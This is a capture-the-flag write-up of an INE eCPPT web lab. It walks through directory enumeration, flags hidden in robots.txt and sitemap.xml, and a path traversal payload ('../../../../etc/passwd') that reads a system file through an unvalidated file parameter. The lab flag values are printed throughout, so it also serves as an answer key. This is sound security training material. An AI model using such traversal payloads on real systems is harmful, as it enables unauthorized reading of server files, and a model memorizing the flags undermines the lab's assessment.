# Web Application Penetration Testing CTF 1

**Platform:** INE Security  
**Course / Certification:** eCPPT (Certified Professional Penetration Tester)  
**Category:** Web Application Penetration Testing  
**Difficulty:** Easy  
**Date Completed:** 2026-12-11  
**Flags Captured:** 5/5 ✅  

---

## 📝 Objective / Summary

This Skill Check lab validates foundational web application reconnaissance, content discovery, and Local File Inclusion (LFI) / Path Traversal testing against `http://target.ine.local`. Every step below is documented in strict chronological order with commands, URLs, explanations, and screenshots so it can serve as a complete **eCPPT exam reference**.

**Assessment Progression:**
- **Task 1 (Flag 1):** Perform directory brute-forcing (`dirb`) and inspect `robots.txt` to uncover crawling restrictions, valid endpoints, sitemap location, and **Flag 1**.
- **Task 2 (Flag 2):** Analyze the XML blueprint (`sitemap.xml`) to map application routes and extract **Flag 2** from XML comments.
- **Task 3 (Flag 3):** Test the `/view_file` parameter discovered during reconnaissance and directly access `secret.txt` (`?file=secret.txt`) to recover **Flag 3**.
- **Task 4 (Flag 4):** Validate directory discovery results with `gobuster`, investigate the exposed `/special` endpoint, and retrieve **Flag 4** from `/special/flag.txt`.
- **Task 5 (Flag 5):** Test `/view_file` for Path Traversal (`../../../../etc/passwd`) due to missing path sanitization and extract **Flag 5** from `/etc/passwd`.

![Lab Overview Completed](./images/15_lab_overview_completed.jpg)

---

## 🛠️ Tools Used

| Tool | Purpose in This Lab |
|---|---|
| **Dirb (`v2.22`)** | Fast dictionary-based web content and endpoint discovery |
| **Gobuster (`v3.6`)** | Multi-threaded directory brute-forcing to confirm hidden paths |
| **Mozilla Firefox** | Manual endpoint inspection, parameter testing, and payload verification |
| **Wordlist** | `/usr/share/wordlists/dirb/common.txt` (4,612 common web paths) |

---

## 🌐 Target Information

| Parameter | Details |
|---|---|
| **Target Hostname** | `target.ine.local` |
| **Target URL** | `http://target.ine.local` |
| **Discovered Endpoints** | `/robots.txt`, `/sitemap.xml`, `/special`, `/view_file` |
| **Primary Vulnerability** | Unvalidated `file` GET parameter leading to Arbitrary File Read / Path Traversal |

---

## 🔍 Step-by-Step Walkthrough (In Exact Order)

### Step 1: Initial Directory Enumeration with `dirb`

Whenever you start assessing a web target (`http://target.ine.local`), begin by enumerating hidden files and directories using a standard dictionary scan. Here we run `dirb` with its default common wordlist (`/usr/share/wordlists/dirb/common.txt`):

```bash
dirb http://target.ine.local
```

**Why this command works:**
- `dirb` sends HTTP `GET` requests for 4,612 common directories and filenames against the target root.
- Any path returning HTTP `200 OK` (or redirects like `301`/`302`) reveals valid application routes without manual guessing.

**Terminal Output:**
```text
-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Fri Dec 11 12:01:43 2026
URL_BASE: http://target.ine.local/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://target.ine.local/ ----
+ http://target.ine.local/robots.txt (CODE:200|SIZE:329)                                                                                                                                      
+ http://target.ine.local/sitemap.xml (CODE:200|SIZE:1054)                                                                                                                                     
+ http://target.ine.local/special (CODE:200|SIZE:132)                                                                                                                                          
                                                                                                                                                                                          
-----------------
END_TIME: Fri Dec 11 12:01:47 2026
DOWNLOADED: 4612 - FOUND: 3
```

Three accessible endpoints (`HTTP 200`) are discovered immediately:
1. `/robots.txt` (`329` bytes)
2. `/sitemap.xml` (`1054` bytes)
3. `/special` (`132` bytes)

![Dirb Scan Discovering robots.txt](./images/01_dirb_robots_discovery.jpg)

---

### Step 2: Inspecting `robots.txt` (Flag 1)

`robots.txt` tells search engine crawlers which paths should or should not be indexed. From a penetration testing perspective, it frequently exposes sensitive routes, query parameters, and developer comments.

Open `robots.txt` in Firefox (or fetch it via `curl http://target.ine.local/robots.txt`):

```text
http://target.ine.local/robots.txt
```

**Response Content:**
```text
User-agent: *
Disallow: /view_file/
Allow: /view_file?file=applicationAttacks.txt
Allow: /view_file?file=malwareAttacks.txt
Allow: /view_file?file=threatVector.txt
Allow: /view_file?file=vulnerabilities.txt
Crawl-delay: 10

# FLAG1_92900a8fedd84d048ec1015a9084c657
# Sitemap Location
Sitemap: http://target.ine.local/sitemap.xml
```

**Key Takeaways from `robots.txt`:**
- It reveals a dynamic endpoint `/view_file` accepting a `file=` GET parameter.
- It lists four legitimate text files (`applicationAttacks.txt`, `malwareAttacks.txt`, `threatVector.txt`, `vulnerabilities.txt`).
- It explicitly points to the sitemap URL (`http://target.ine.local/sitemap.xml`).
- It contains **Flag 1** inside a comment line.

![robots.txt Revealing Flag 1](./images/02_robots_txt_flag1.jpg)

✅ **Flag 1 Captured:** `FLAG1_92900a8fedd84d048ec1015a9084c657`

---

### Step 3: Reviewing `dirb` Output for `sitemap.xml`

Referring back to our initial `dirb` scan, the second discovered resource is `http://target.ine.local/sitemap.xml` (`CODE:200|SIZE:1054`), which was also referenced at the bottom of `robots.txt`.

![Dirb Output Highlighting sitemap.xml](./images/03_dirb_sitemap_discovery.jpg)

---

### Step 4: Analyzing `sitemap.xml` (Flag 2)

A `sitemap.xml` file acts as a blueprint of the website's indexed URLs. Always inspect the full XML source because developers sometimes leave sensitive paths or comments at the bottom of the file.

Navigate to:
```text
http://target.ine.local/sitemap.xml
```

**Relevant XML Entries:**
```xml
<url>
  <loc>http://target.ine.local/view_file?file=applicationAttacks.txt</loc>
  <lastmod>2025-01-04</lastmod>
  <priority>0.8</priority>
</url>
<url>
  <loc>http://target.ine.local/view_file?file=malwareAttacks.txt</loc>
  <lastmod>2025-01-04</lastmod>
  <priority>0.8</priority>
</url>
<url>
  <loc>http://target.ine.local/view_file?file=threatVector.txt</loc>
  <lastmod>2025-01-04</lastmod>
  <priority>0.8</priority>
</url>
<url>
  <loc>http://target.ine.local/view_file?file=vulnerabilities.txt</loc>
  <lastmod>2025-01-04</lastmod>
  <priority>0.8</priority>
</url>
<!-- FLAG2_53c3f66c4d7347f3b297531fd836029f -->
</urlset>
```

Scrolling to the closing `</urlset>` tag exposes an HTML/XML comment containing **Flag 2**.

![sitemap.xml Revealing Flag 2](./images/04_sitemap_xml_flag2.jpg)

✅ **Flag 2 Captured:** `FLAG2_53c3f66c4d7347f3b297531fd836029f`

---

### Step 5: Testing Normal Behavior of the `/view_file` Endpoint

Before attempting to manipulate any parameter, always observe how the endpoint behaves under normal input. Open one of the URLs found in `robots.txt` and `sitemap.xml`:

```text
http://target.ine.local/view_file?file=applicationAttacks.txt
```

**Observation:**
- The page titled **File Viewer** reads `applicationAttacks.txt` from the server and prints its contents directly onto the HTML page.
- Because a user-supplied query parameter (`file=...`) directly references a server-side file, this is a prime candidate for **Arbitrary File Read / Path Traversal** testing.

![Normal File Viewer Behavior](./images/05_file_viewer_normal.jpg)

---

### Step 6: Accessing `secret.txt` via the `file` Parameter

Task 3 directs us to locate `secret.txt` using a web application vulnerability. Since `/view_file` loads files specified by name in the `file` parameter without enforcing an allowlist, test whether `secret.txt` resides in the same directory by replacing the filename in the URL:

```text
http://target.ine.local/view_file?file=secret.txt
```

![Testing secret.txt in URL Bar](./images/06_view_file_secret_url.jpg)

---

### Step 7: Extracting Flag 3 from `secret.txt`

Submitting the request loads `secret.txt` inside the **File Viewer** container, confirming that the endpoint does not restrict access solely to the four files listed in `robots.txt`:

```text
FLAG3_fef73e5e53ae44c8976e8d940626780a
```

![Flag 3 from secret.txt](./images/07_view_file_secret_flag3.jpg)

✅ **Flag 3 Captured:** `FLAG3_fef73e5e53ae44c8976e8d940626780a`

---

### Step 8: Verifying Directory Discovery with `gobuster`

In an exam environment, verifying initial scan results or running a faster multi-threaded scan with `gobuster` ensures no endpoints were missed. Run `gobuster` in `dir` mode using the `common.txt` wordlist:

```bash
gobuster dir -u http://target.ine.local -w /usr/share/wordlists/dirb/common.txt
```

**Flag Breakdown:**
- `dir`: Enables directory and file brute-forcing mode.
- `-u http://target.ine.local`: Specifies the target base URL.
- `-w /usr/share/wordlists/dirb/common.txt`: Specifies the dictionary wordlist.

![Running Gobuster Command](./images/08_gobuster_command.jpg)

---

### Step 9: Reviewing `gobuster` Results for Hidden Paths

**Gobuster Output:**
```text
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://target.ine.local
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/robots.txt           (Status: 200) [Size: 329]
/sitemap.xml          (Status: 200) [Size: 1054]
/special              (Status: 200) [Size: 132]
Progress: 4614 / 4615 (99.98%)
===============================================================
Finished
===============================================================
```

`gobuster` confirms `/special` returns `Status: 200` with a response size of `132` bytes.

![Gobuster Output Showing /special](./images/09_gobuster_special_found.jpg)

---

### Step 10: Exploring the `/special` Endpoint

Navigate to the newly verified `/special` endpoint in Firefox:

```text
http://target.ine.local/special
```

The page displays a heading **Secret Files** with two clickable links:
- `readme.txt`
- `flag.txt`

![Secret Files Page at /special](./images/10_special_directory_index.jpg)

---

### Step 11: Selecting `flag.txt` under `/special`

Click on (or navigate directly to) `flag.txt` inside the `/special` route.

![Selecting flag.txt Link](./images/11_special_flag_link.jpg)

---

### Step 12: Retrieving Flag 4 from `/special/flag.txt`

Opening `http://target.ine.local/special/flag.txt` displays the plaintext flag directly in the browser:

```text
http://target.ine.local/special/flag.txt
```

**Output:**
```text
FLAG4_b5b465d427be4131935d31d7d1c5aa33
```

![Flag 4 at /special/flag.txt](./images/12_special_flag4.png)

✅ **Flag 4 Captured:** `FLAG4_b5b465d427be4131935d31d7d1c5aa33`

---

### Step 13: Testing Path Traversal to Read `/etc/passwd`

Now test whether the `/view_file?file=` parameter is vulnerable to **Directory / Path Traversal** (escaping the web application's intended folder to read arbitrary Linux system files).

By prepending `../` sequences, we traverse up the filesystem tree toward `/` and target `/etc/passwd`:

```text
http://target.ine.local/view_file?file=../../../../etc/passwd
```

**Why `../../../../etc/passwd` works:**
- Each `../` moves up one directory level from the web application's file directory (for example, `/var/www/html/files/`).
- Using four or more `../` sequences reliably reaches the root `/` directory on Linux, allowing access to `/etc/passwd` (which is world-readable).

![Path Traversal Payload in URL Bar](./images/13_path_traversal_etc_passwd_url.jpg)

---

### Step 14: Capturing Flag 5 from `/etc/passwd`

The server reads `/etc/passwd` without filtering `../` sequences and renders the entire system user file inside the File Viewer box:

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
#FLAG5_b8863df55e3543e5a17aa2915fdacb2c
```

The final comment line at the bottom of `/etc/passwd` contains **Flag 5**.

![Flag 5 Extracted from /etc/passwd](./images/14_etc_passwd_flag5.jpg)

✅ **Flag 5 Captured:** `FLAG5_b8863df55e3543e5a17aa2915fdacb2c`

---

## 🏁 Flags / Objectives Summary

| Flag # | Lab Objective | Endpoint / Payload | Flag Value |
|:---:|---|---|---|
| **Flag 1** | Investigate crawling restrictions to reveal hidden clues | `http://target.ine.local/robots.txt` | `FLAG1_92900a8fedd84d048ec1015a9084c657` |
| **Flag 2** | Analyze the blueprint of the site (`sitemap.xml`) | `http://target.ine.local/sitemap.xml` | `FLAG2_53c3f66c4d7347f3b297531fd836029f` |
| **Flag 3** | Locate `secret.txt` via missing access controls on `/view_file` | `http://target.ine.local/view_file?file=secret.txt` | `FLAG3_fef73e5e53ae44c8976e8d940626780a` |
| **Flag 4** | Discover hidden `/special` directory using `dirb`/`gobuster` | `http://target.ine.local/special/flag.txt` | `FLAG4_b5b465d427be4131935d31d7d1c5aa33` |
| **Flag 5** | Read arbitrary system files via Path Traversal | `http://target.ine.local/view_file?file=../../../../etc/passwd` | `FLAG5_b8863df55e3543e5a17aa2915fdacb2c` |

---

## 🧠 Key Learnings & eCPPT Exam Takeaways

1. **Always Check Standard Discovery Files First:**
   - Check `/robots.txt` and `/sitemap.xml` before heavy fuzzing—they frequently disclose valid endpoints, URL parameters (`?file=`), and hidden directories.
   - Always inspect the raw page source or XML comments (`<!-- ... -->`).

2. **Combine Directory Enumeration with Parameter Analysis:**
   - Running `dirb` or `gobuster` against the base URL reveals unlinked paths (`/special`) that are not referenced in `robots.txt` or `sitemap.xml`.

3. **Recognize File-Handling Parameters Immediately:**
   - Any URL parameter referencing a filename (`?file=`, `?page=`, `?doc=`, `?path=`, `?template=`) should always be tested for:
     1. **Missing Authorization / Allowlist Checks** (e.g., swapping `applicationAttacks.txt` for `secret.txt`).
     2. **Path Traversal / Local File Inclusion** (e.g., `../../../../etc/passwd`).

4. **Remediation Best Practices:**
   - Never pass raw user input directly to filesystem read functions.
   - Enforce strict allowlists mapping safe identifiers (e.g., `id=1`) to fixed file paths, or sanitize/resolve canonical paths using `realpath()` and verify the resolved path stays strictly inside the permitted base directory.
